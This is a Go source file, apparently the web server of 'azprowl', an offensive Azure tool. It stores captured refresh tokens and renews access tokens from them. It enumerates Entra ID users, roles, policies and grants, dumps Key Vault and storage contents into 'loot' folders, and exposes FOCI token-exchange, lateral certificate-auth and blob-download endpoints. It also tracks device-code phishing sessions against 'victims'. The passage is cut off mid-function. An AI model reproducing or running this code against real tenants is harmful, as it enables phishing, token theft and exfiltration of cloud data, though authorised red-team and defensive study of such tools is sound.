// Package server hosts the azprowl web UI and HTTP API.
package server

import (
	"crypto/rand"
	"embed"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"regexp"
	"runtime"
	"sort"
	"strings"
	"sync"
	"time"

	"azprowl/internal/arm"
	"azprowl/internal/auth"
	"azprowl/internal/entra"
	"azprowl/internal/enum"
	"azprowl/internal/graph"
	"azprowl/internal/kv"
	"azprowl/internal/logicapps"
	"azprowl/internal/storage"
	"azprowl/internal/store"
)

//go:embed ui
var uiFS embed.FS

func uiFile(name string) []byte {
	b, err := uiFS.ReadFile("ui/" + name)
	if err != nil {
		return nil
	}
	return b
}

type runRecord struct {
	logCh chan string
	// kvResult is populated by handleRun (Key Vault enumeration) so
	// /api/kv/result/:id can return the structured table data after the
	// SSE `done` event. Nil for non-KV runs.
	kvResult *kv.Result
}

var (
	runsMu sync.Mutex
	runs   = make(map[string]*runRecord)
)

// Start opens the token database and serves the web UI + HTTP API on addr:port.
func Start(addr, port string, openBrowser bool) {
	if err := store.Open(); err != nil {
		fmt.Fprintf(os.Stderr, "[-] Token database failed to open: %v\n", err)
		fmt.Fprintln(os.Stderr, "    azprowl cannot run without a token store. Refusing to start.")
		os.Exit(1)
	}

	listenAddr := addr + ":" + port
	baseURL := "http://" + listenAddr

	mux := http.NewServeMux()
	mux.HandleFunc("/", serveUI)
	mux.HandleFunc("/logo.png", serveLogo)
	mux.HandleFunc("/tokens.css", serveTokensCSS)
	mux.HandleFunc("/styles.css", serveStyles)
	mux.HandleFunc("/app.js", serveApp)
	mux.HandleFunc("/api/shutdown", handleShutdown)
	mux.HandleFunc("/run", handleRun)
	mux.HandleFunc("/stream/", handleStream)
	mux.HandleFunc("/api/kv/result/", handleKVResult)
	mux.HandleFunc("/storage-run", handleStorageRun)
	mux.HandleFunc("/storage-stream/", handleStorageStream)

	mux.HandleFunc("/api/tokens", handleTokens)
	mux.HandleFunc("/api/tokens/", handleTokenByID)

	mux.HandleFunc("/api/devicecode/start", handleDeviceCodeStart)
	mux.HandleFunc("/api/devicecode/stream/", handleDeviceCodeStream)
	mux.HandleFunc("/api/devicecode/list", handleDeviceCodeList)
	mux.HandleFunc("/api/devicecode/", handleDeviceCodeByID)

	mux.HandleFunc("/api/entra/users", handleEntraUsers)
	mux.HandleFunc("/api/entra/serviceprincipals", handleEntraServicePrincipals)
	mux.HandleFunc("/api/entra/groups", handleEntraGroups)
	mux.HandleFunc("/api/entra/roles", handleEntraRoles)
	mux.HandleFunc("/api/entra/admin-units", handleEntraAdminUnits)
	mux.HandleFunc("/api/entra/oauth-grants", handleEntraOAuthGrants)
	mux.HandleFunc("/api/entra/tenant-policy", handleEntraTenantPolicy)
	mux.HandleFunc("/api/entra/group-owners", handleEntraGroupOwners)
	mux.HandleFunc("/api/entra/graph-app-role-grants", handleEntraGraphAppRoleGrants)

	mux.HandleFunc("/api/graph/devices", handleGraphDevices)
	mux.HandleFunc("/api/graph/applications", handleGraphApplications)
	mux.HandleFunc("/api/graph/caps", handleGraphCAPs)
	mux.HandleFunc("/api/graph/onedrive", handleGraphOneDrive)
	mux.HandleFunc("/api/graph/onedrive/download", handleOneDriveDownload)

	mux.HandleFunc("/api/foci/exchange", handleFOCIExchange)

	mux.HandleFunc("/api/lateral/cert-auth", handleCertAuth)

	mux.HandleFunc("/enum-run", handleEnumRun)
	mux.HandleFunc("/enum-stream/", handleEnumStream)

	mux.HandleFunc("/api/logicapps/list", handleLogicAppsList)
	mux.HandleFunc("/api/logicapps/runs", handleLogicAppsRuns)
	mux.HandleFunc("/api/logicapps/actions", handleLogicAppsActions)

	mux.HandleFunc("/api/blob/accounts", handleBlobAccounts)
	mux.HandleFunc("/api/blob/containers", handleBlobContainers)
	mux.HandleFunc("/api/blob/list", handleBlobList)
	mux.HandleFunc("/api/blob/download", handleBlobDownload)
	mux.HandleFunc("/api/blob/view", handleBlobView)

	fmt.Print(startupBanner)
	fmt.Printf("  Server:  %s\n", baseURL)
	fmt.Println("  Press Ctrl+C to stop.")
	fmt.Println()

	if openBrowser {
		go func() {
			time.Sleep(300 * time.Millisecond)
			openURL(baseURL)
		}()
	}

	srv := &http.Server{
		Addr:    listenAddr,
		Handler: mux,
	}
	if err := srv.ListenAndServe(); err != nil {
		fmt.Fprintf(os.Stderr, "[-] Server error: %v\n", err)
		os.Exit(1)
	}
}

func serveUI(w http.ResponseWriter, r *http.Request) {
	if r.URL.Path != "/" {
		http.NotFound(w, r)
		return
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("X-Content-Type-Options", "nosniff")
	w.Write(uiFile("index.html")) //nolint:errcheck
}

func serveLogo(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "image/png")
	w.Header().Set("Cache-Control", "public, max-age=86400")
	w.Header().Set("X-Content-Type-Options", "nosniff")
	w.Write(uiFile("logo.png")) //nolint:errcheck
}

func serveStyles(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "text/css; charset=utf-8")
	w.Header().Set("X-Content-Type-Options", "nosniff")
	w.Write(uiFile("styles.css")) //nolint:errcheck
}

func serveTokensCSS(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "text/css; charset=utf-8")
	w.Header().Set("X-Content-Type-Options", "nosniff")
	w.Write(uiFile("tokens.css")) //nolint:errcheck
}

func serveApp(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("Content-Type", "application/javascript; charset=utf-8")
	w.Header().Set("X-Content-Type-Options", "nosniff")
	w.Write(uiFile("app.js")) //nolint:errcheck
}

// handleShutdown lets the UI's Exit button stop the server process.
// Fires acknowledgement back, then os.Exit after a short delay so the
// HTTP response makes it to the browser before the connection tears down.
func handleShutdown(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	w.Header().Set("Content-Type", "application/json")
	w.Write([]byte(`{"status":"shutting down"}`)) //nolint:errcheck
	go func() {
		time.Sleep(200 * time.Millisecond)
		fmt.Fprintln(os.Stderr, "[*] /api/shutdown received — exiting.")
		os.Exit(0)
	}()
}

// ── Key Vault ────────────────────────────────────────────────────────────────

type runRequest struct {
	TokenID    string `json:"tokenId"`
	VaultName  string `json:"vaultName"`
	OutputPath string `json:"outputPath"`
}

func handleRun(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}

	var req runRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid JSON body", http.StatusBadRequest)
		return
	}

	if req.TokenID == "" {
		http.Error(w, "tokenId is required (set an active token first)", http.StatusBadRequest)
		return
	}
	t, err := store.Get(req.TokenID)
	if err != nil {
		http.Error(w, "active token not found: "+err.Error(), http.StatusBadRequest)
		return
	}

	outputPath := req.OutputPath
	if outputPath == "" {
		outputPath = "./loot/kv"
	}

	cfg := kv.Config{
		RefreshToken: t.RefreshToken,
		ClientID:     t.ClientID,
		TenantID:     t.TenantID,
		VaultName:    req.VaultName,
		OutputPath:   outputPath,
		KVAPIVersion: "7.4",
		SourceLabel:  t.Label,
	}

	id := newRunID()
	rec := &runRecord{
		logCh:    make(chan string, 512),
		kvResult: &kv.Result{},
	}

	runsMu.Lock()
	runs[id] = rec
	runsMu.Unlock()

	go func() {
		kv.RunWithResult(cfg, rec.logCh, rec.kvResult)
		close(rec.logCh)
		time.AfterFunc(5*time.Minute, func() {
			runsMu.Lock()
			delete(runs, id)
			runsMu.Unlock()
		})
	}()

	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]string{"id": id}) //nolint:errcheck
}

// handleKVResult returns the structured Key Vault result for a run, used by
// the inline Key Vault tables after the SSE `done` event fires. Result is
// kept in memory for 5 minutes after Run completes (same TTL as the run
// record itself).
func handleKVResult(w http.ResponseWriter, r *http.Request) {
	id := strings.TrimPrefix(r.URL.Path, "/api/kv/result/")
	if id == "" {
		http.Error(w, "missing run id", http.StatusBadRequest)
		return
	}
	runsMu.Lock()
	rec, ok := runs[id]
	runsMu.Unlock()
	if !ok {
		http.Error(w, "run not found", http.StatusNotFound)
		return
	}
	if rec.kvResult == nil {
		http.Error(w, "no kv result for this run", http.StatusNotFound)
		return
	}
	snap := rec.kvResult.Snapshot()
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(snap) //nolint:errcheck
}

func handleStream(w http.ResponseWriter, r *http.Request) {
	streamRun(w, r, "/stream/")
}

// ── Storage ──────────────────────────────────────────────────────────────────

type storageRunRequest struct {
	TokenID            string `json:"tokenId"`
	StorageAccountName string `json:"storageAccountName"`
	OutputPath         string `json:"outputPath"`
	ListBlobs          bool   `json:"listBlobs"`
}

func handleStorageRun(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	var req storageRunRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid JSON body", http.StatusBadRequest)
		return
	}
	if req.TokenID == "" {
		http.Error(w, "tokenId is required (set an active token first)", http.StatusBadRequest)
		return
	}
	t, err := store.Get(req.TokenID)
	if err != nil {
		http.Error(w, "active token not found: "+err.Error(), http.StatusBadRequest)
		return
	}
	outputPath := req.OutputPath
	if outputPath == "" {
		outputPath = "./loot/storage"
	}
	cfg := storage.Config{
		RefreshToken:       t.RefreshToken,
		ClientID:           t.ClientID,
		TenantID:           t.TenantID,
		StorageAccountName: req.StorageAccountName,
		OutputPath:         outputPath,
		ListBlobs:          req.ListBlobs,
		SourceLabel:        t.Label,
	}
	id := newRunID()
	rec := &runRecord{logCh: make(chan string, 512)}
	runsMu.Lock()
	runs[id] = rec
	runsMu.Unlock()
	go func() {
		storage.Run(cfg, rec.logCh)
		close(rec.logCh)
		time.AfterFunc(5*time.Minute, func() {
			runsMu.Lock()
			delete(runs, id)
			runsMu.Unlock()
		})
	}()
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]string{"id": id}) //nolint:errcheck
}

func handleStorageStream(w http.ResponseWriter, r *http.Request) {
	streamRun(w, r, "/storage-stream/")
}

// ── Azure Enumeration ────────────────────────────────────────────────────────

type enumRunRequest struct {
	TokenID string `json:"tokenId"`
}

func handleEnumRun(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	var req enumRunRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, "invalid JSON body", http.StatusBadRequest)
		return
	}
	if req.TokenID == "" {
		http.Error(w, "tokenId is required (set an active token first)", http.StatusBadRequest)
		return
	}
	t, err := store.Get(req.TokenID)
	if err != nil {
		http.Error(w, "active token not found: "+err.Error(), http.StatusBadRequest)
		return
	}
	cfg := enum.Config{
		RefreshToken: t.RefreshToken,
		ClientID:     t.ClientID,
		TenantID:     t.TenantID,
	}
	id := newRunID()
	rec := &runRecord{logCh: make(chan string, 512)}
	runsMu.Lock()
	runs[id] = rec
	runsMu.Unlock()
	go func() {
		enum.Run(cfg, rec.logCh)
		close(rec.logCh)
		time.AfterFunc(5*time.Minute, func() {
			runsMu.Lock()
			delete(runs, id)
			runsMu.Unlock()
		})
	}()
	w.Header().Set("Content-Type", "application/json")
	json.NewEncoder(w).Encode(map[string]string{"id": id}) //nolint:errcheck
}

func handleEnumStream(w http.ResponseWriter, r *http.Request) {
	streamRun(w, r, "/enum-stream/")
}

// streamRun is a shared SSE writer for all the recon endpoints.
func streamRun(w http.ResponseWriter, r *http.Request, prefix string) {
	id := strings.TrimPrefix(r.URL.Path, prefix)
	if id == "" {
		http.Error(w, "missing run id", http.StatusBadRequest)
		return
	}

	runsMu.Lock()
	rec, ok := runs[id]
	runsMu.Unlock()

	if !ok {
		http.Error(w, "run not found", http.StatusNotFound)
		return
	}

	w.Header().Set("Content-Type", "text/event-stream")
	w.Header().Set("Cache-Control", "no-cache")
	w.Header().Set("Connection", "keep-alive")
	w.Header().Set("X-Accel-Buffering", "no")

	flusher, ok := w.(http.Flusher)
	if !ok {
		http.Error(w, "streaming unsupported", http.StatusInternalServerError)
		return
	}

	for line := range rec.logCh {
		encoded, err := json.Marshal(line)
		if err != nil {
			continue
		}
		fmt.Fprintf(w, "data: %s\n\n", encoded)
		flusher.Flush()
	}

	fmt.Fprintf(w, "event: done\ndata: {}\n\n")
	flusher.Flush()
}

// ── Tokens ────────────────────────────────────────────────────────────────────

func handleTokens(w http.ResponseWriter, r *http.Request) {
	switch r.Method {
	case http.MethodGet:
		entries, err := store.List()
		if err != nil {
			jsonError(w, "failed to list tokens: "+err.Error(), http.StatusInternalServerError)
			return
		}
		// Newest-first by CreatedAt — old records (CreatedAt zero, from
		// before that field existed) sort to the bottom by virtue of
		// time.Time's zero value being older than any real timestamp.
		sort.SliceStable(entries, func(i, j int) bool {
			return entries[i].CreatedAt.After(entries[j].CreatedAt)
		})
		respondJSON(w, entries)

	case http.MethodPost:
		var req struct {
			RefreshToken string `json:"refreshToken"`
			ClientID     string `json:"clientId"`
			TenantID     string `json:"tenantId"`
		}
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			jsonError(w, "invalid JSON body", http.StatusBadRequest)
			return
		}
		if req.RefreshToken == "" || req.ClientID == "" || req.TenantID == "" {
			jsonError(w, "refreshToken, clientId, and tenantId are required", http.StatusBadRequest)
			return
		}

		const graphScope = "https://graph.microsoft.com/.default"
		accessToken, newRefresh, expiresIn, err := auth.Exchange(req.TenantID, req.ClientID, req.RefreshToken, graphScope)
		if err != nil {
			jsonError(w, "token exchange failed: "+err.Error(), http.StatusBadGateway)
			return
		}

		refreshStored := newRefresh
		if refreshStored == "" {
			refreshStored = req.RefreshToken
		}

		entry := store.TokenEntry{
			Label:        auth.Label(accessToken),
			TenantID:     req.TenantID,
			ClientID:     req.ClientID,
			AccessToken:  accessToken,
			RefreshToken: refreshStored,
			ExpiresAt:    time.Now().Add(time.Duration(expiresIn) * time.Second),
			Scopes:       graphScope,
		}
		if err := store.Save(entry); err != nil {
			jsonError(w, "failed to save token: "+err.Error(), http.StatusInternalServerError)
			return
		}
		respondJSON(w, entry)

	default:
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
	}
}

// freshGraphToken returns a Graph-scoped access token for t, refreshing via
// the refresh token if the cached access token is missing or close to
// expiring. Refresh results are persisted so subsequent calls see the new
// state (fixes the "stale cached AccessToken" bug — the original handlers
// were using whatever access token was minted at device-code-flow time,
// which expires after ~1 hour while the refresh token stays good for days).
func freshGraphToken(t store.TokenEntry) (string, error) {
	if t.AccessToken != "" && time.Until(t.ExpiresAt) > 5*time.Minute {
		return t.AccessToken, nil
	}
	if t.RefreshToken == "" {
		return "", fmt.Errorf("cached access token expired and no refresh token to renew it")
	}
	scope := t.Scopes
	if scope == "" {
		scope = "https://graph.microsoft.com/.default offline_access"
	}
	freshAT, newRT, expiresIn, err := auth.Exchange(t.TenantID, t.ClientID, t.RefreshToken, scope)
	if err != nil {
		return "", fmt.Errorf("token refresh failed (scope=%q): %w", scope, err)
	}
	t.AccessToken = freshAT
	if newRT != "" {
		t.RefreshToken = newRT
	}
	t.ExpiresAt = time.Now().Add(time.Duration(expiresIn) * time.Second)
	_ = store.Save(t)
	return freshAT, nil
}

func handleTokenByID(w http.ResponseWriter, r *http.Request) {
	path := strings.TrimPrefix(r.URL.Path, "/api/tokens/")
	parts := strings.SplitN(path, "/", 2)
	id := parts[0]
	action := ""
	if len(parts) == 2 {
		action = parts[1]
	}

	if id == "" {
		jsonError(w, "missing token id", http.StatusBadRequest)
		return
	}

	switch action {
	case "":
		if r.Method != http.MethodDelete {
			jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
			return
		}
		if err := store.Delete(id); err != nil {
			jsonError(w, "delete failed: "+err.Error(), http.StatusInternalServerError)
			return
		}
		respondJSON(w, map[string]string{"status": "deleted"})

	case "refresh":
		if r.Method != http.MethodPost {
			jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
			return
		}
		entry, err := store.Get(id)
		if err != nil {
			jsonError(w, "token not found: "+err.Error(), http.StatusNotFound)
			return
		}
		accessToken, newRefresh, expiresIn, err := auth.Exchange(entry.TenantID, entry.ClientID, entry.RefreshToken, entry.Scopes)
		if err != nil {
			jsonError(w, "token refresh failed: "+err.Error(), http.StatusBadGateway)
			return
		}
		entry.AccessToken = accessToken
		if newRefresh != "" {
			entry.RefreshToken = newRefresh
		}
		entry.ExpiresAt = time.Now().Add(time.Duration(expiresIn) * time.Second)
		if err := store.Save(entry); err != nil {
			jsonError(w, "failed to persist refreshed token: "+err.Error(), http.StatusInternalServerError)
			return
		}
		respondJSON(w, entry)

	case "notes":
		if r.Method != http.MethodPost {
			jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
			return
		}
		var body struct {
			Notes string `json:"notes"`
		}
		if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
			jsonError(w, "invalid JSON body", http.StatusBadRequest)
			return
		}
		entry, err := store.Get(id)
		if err != nil {
			jsonError(w, "token not found: "+err.Error(), http.StatusNotFound)
			return
		}
		entry.Notes = body.Notes
		if err := store.Save(entry); err != nil {
			jsonError(w, "failed to save notes: "+err.Error(), http.StatusInternalServerError)
			return
		}
		respondJSON(w, map[string]string{"status": "saved"})

	case "label":
		if r.Method != http.MethodPost {
			jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
			return
		}
		var body struct {
			Label string `json:"label"`
		}
		if err := json.NewDecoder(r.Body).Decode(&body); err != nil {
			jsonError(w, "invalid JSON body", http.StatusBadRequest)
			return
		}
		body.Label = strings.TrimSpace(body.Label)
		if body.Label == "" {
			jsonError(w, "label cannot be empty", http.StatusBadRequest)
			return
		}
		if len(body.Label) > 100 {
			jsonError(w, "label too long (max 100 chars)", http.StatusBadRequest)
			return
		}
		entry, err := store.Get(id)
		if err != nil {
			jsonError(w, "token not found: "+err.Error(), http.StatusNotFound)
			return
		}
		entry.Label = body.Label
		if err := store.Save(entry); err != nil {
			jsonError(w, "failed to save label: "+err.Error(), http.StatusInternalServerError)
			return
		}
		respondJSON(w, map[string]string{"status": "saved", "label": body.Label})

	default:
		jsonError(w, "not found", http.StatusNotFound)
	}
}

// ── Graph ─────────────────────────────────────────────────────────────────────

func resolveToken(r *http.Request) (store.TokenEntry, error) {
	var req struct {
		TokenID string `json:"tokenId"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		return store.TokenEntry{}, fmt.Errorf("invalid JSON body")
	}
	if req.TokenID == "" {
		return store.TokenEntry{}, fmt.Errorf("tokenId is required")
	}
	return store.Get(req.TokenID)
}

// ── Entra ID (directory objects via Graph) ────────────────────────────────────

func handleEntraUsers(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	results, err := entra.ListUsers(at)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, results)
}

func handleEntraServicePrincipals(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	results, err := entra.ListServicePrincipals(at)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, results)
}

func handleEntraGroups(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	results, err := entra.ListGroups(at)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, results)
}

func handleEntraRoles(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	results, err := entra.ListDirectoryRoles(at)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, results)
}

func handleEntraAdminUnits(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	results, err := entra.ListAdminUnits(at)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, results)
}

func handleEntraOAuthGrants(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	results, err := entra.ListOAuth2Grants(at)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, results)
}

func handleEntraTenantPolicy(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	policy, err := entra.GetTenantPolicy(at)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, policy)
}

// handleEntraGroupOwners fetches owners for an operator-supplied subset of
// groups. Bounded so a tenant with 1000 groups doesn't trigger 1000 sequential
// Graph calls — the UI sends the IDs of high-signal groups (admin-pattern +
// dynamic + public M365) it wants to inspect.
func handleEntraGroupOwners(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}

	// Re-fetch groups so we have GroupTypes / DisplayName; the UI doesn't
	// need to ship those on the wire just to map them back here.
	groups, err := entra.ListGroups(at)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}

	// Pre-filter to high-signal groups so we cap N at a reasonable bound.
	// Same heuristics the UI uses for sev=critical/high in the Groups tab.
	adminRe := regexp.MustCompile(`(?i)admin|owner|root|global|priv`)
	subset := make([]entra.Group, 0, len(groups))
	for _, g := range groups {
		isAdminName := adminRe.MatchString(g.DisplayName) || adminRe.MatchString(g.Description)
		isDynamic := false
		isPublicM365 := false
		for _, gt := range g.GroupTypes {
			if gt == "DynamicMembership" {
				isDynamic = true
			}
			if gt == "Unified" && g.Visibility == "Public" {
				isPublicM365 = true
			}
		}
		if isAdminName || isDynamic || isPublicM365 {
			subset = append(subset, g)
		}
	}
	// Bound the sweep at 60 groups so a tenant with hundreds of admin-named
	// groups doesn't stall the whole Enumerate All run.
	if len(subset) > 60 {
		subset = subset[:60]
	}

	results, err := entra.ListGroupOwners(at, subset)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, results)
}

func handleEntraGraphAppRoleGrants(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	results, err := entra.ListGraphAppRoleGrants(at)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, results)
}

func handleGraphDevices(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	results, err := graph.ListDevices(at)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, results)
}

func handleGraphApplications(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	results, err := graph.ListApplications(at)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, results)
}

func handleGraphCAPs(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	results, err := graph.ListCAPs(at)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, results)
}

func handleGraphOneDrive(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	t, err := resolveToken(r)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadRequest)
		return
	}
	at, err := freshGraphToken(t)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	results, err := graph.ListOwnDrive(at)
	if err != nil {
		jsonError(w, err.Error(), http.StatusBadGateway)
		return
	}
	respondJSON(w, results)
}

// ── Device Code Flow ─────────────────────────────────────────────────────────

// dcSession tracks one in-flight device-code phishing session — what was
// shown to the victim, how the polling loop is doing, and the eventual
// outcome (token saved, expired, declined, cancelled). The SessionsTable
// in the Tokens page polls /api/devicecode/list to render this state.
type dcSession struct {
	SessionID        string    `json:"sessionId"`
	Label            string    `json:"label"`
	UserCode         string    `json:"userCode"`
	VerificationURI  string    `json:"verificationUri"`
	ClientID         string    `json:"clientId"`
	TenantID         string    `json:"tenantId"`
	Scope            string    `json:"scope"`
	StartedAt        time.Time `json:"startedAt"`
	Deadline         time.Time `json:"deadline"`
	Status           string    `json:"status"` // pending | approved | expired | failed | cancelled
	ErrorMessage     string    `json:"errorMessage,omitempty"`
	ResultingTokenID string    `json:"resultingTokenId,omitempty"`

	resultCh chan dcResult
	cancelCh chan struct{}
}

type dcResult struct {
	entry *store.TokenEntry
	err   string
}

var (
	dcMu       sync.Mutex
	dcSessions = make(map[string]*dcSession)
)

func (s *dcSession) setStatus(status, errMsg, tokenID string) {
	dcMu.Lock()
	defer dcMu.Unlock()
	s.Status = status
	if errMsg != "" {
		s.ErrorMessage = errMsg
	}
	if tokenID != "" {
		s.ResultingTokenID = tokenID
	}
}

// listDeviceCodeSessions returns a snapshot of every tracked session,
// ordered newest-first. Marks pending sessions whose deadline has passed
// as expired so the UI can drop them from the polling carousel.
func listDeviceCodeSessions() []dcSession {
	dcMu.Lock()
	defer dcMu.Unlock()
	out := make([]dcSession, 0, len(dcSessions))
	now := time.Now()
	for _, s := range dcSessions {
		if s.Status == "pending" && now.After(s.Deadline) {
			s.Status = "expired"
		}
		out = append(out, *s)
	}
	// Sort newest-first by StartedAt.
	for i := 0; i < len(out); i++ {
		for j := i + 1; j < len(out); j++ {
			if out[j].StartedAt.After(out[i].StartedAt) {
				out[i], out[j] = out[j], out[i]
			}
		}
	}
	return out
}

type deviceCodeResponse struct {
	DeviceCode      string `json:"device_code"`
	UserCode        string `json:"user_code"`
	VerificationURI string `json:"verification_uri"`
	ExpiresIn       int    `json:"expires_in"`
	Interval        int    `json:"interval"`
	Message         string `json:"message"`
	Error           string `json:"error"`
	ErrorDesc       string `json:"error_description"`
}

func handleDeviceCodeStart(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonError(w, "method not allowed", http.StatusMethodNotAllowed)
		return
	}
	var req struct {
		TenantID string `json:"tenantId"`
		ClientID string `json:"clientId"`
		Scope    string `json:"scope"`
	}
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		jsonError(w, "invalid JSON body", http.StatusBadRequest)
		return
	}
	if req.TenantID == "" || req.ClientID == "" {
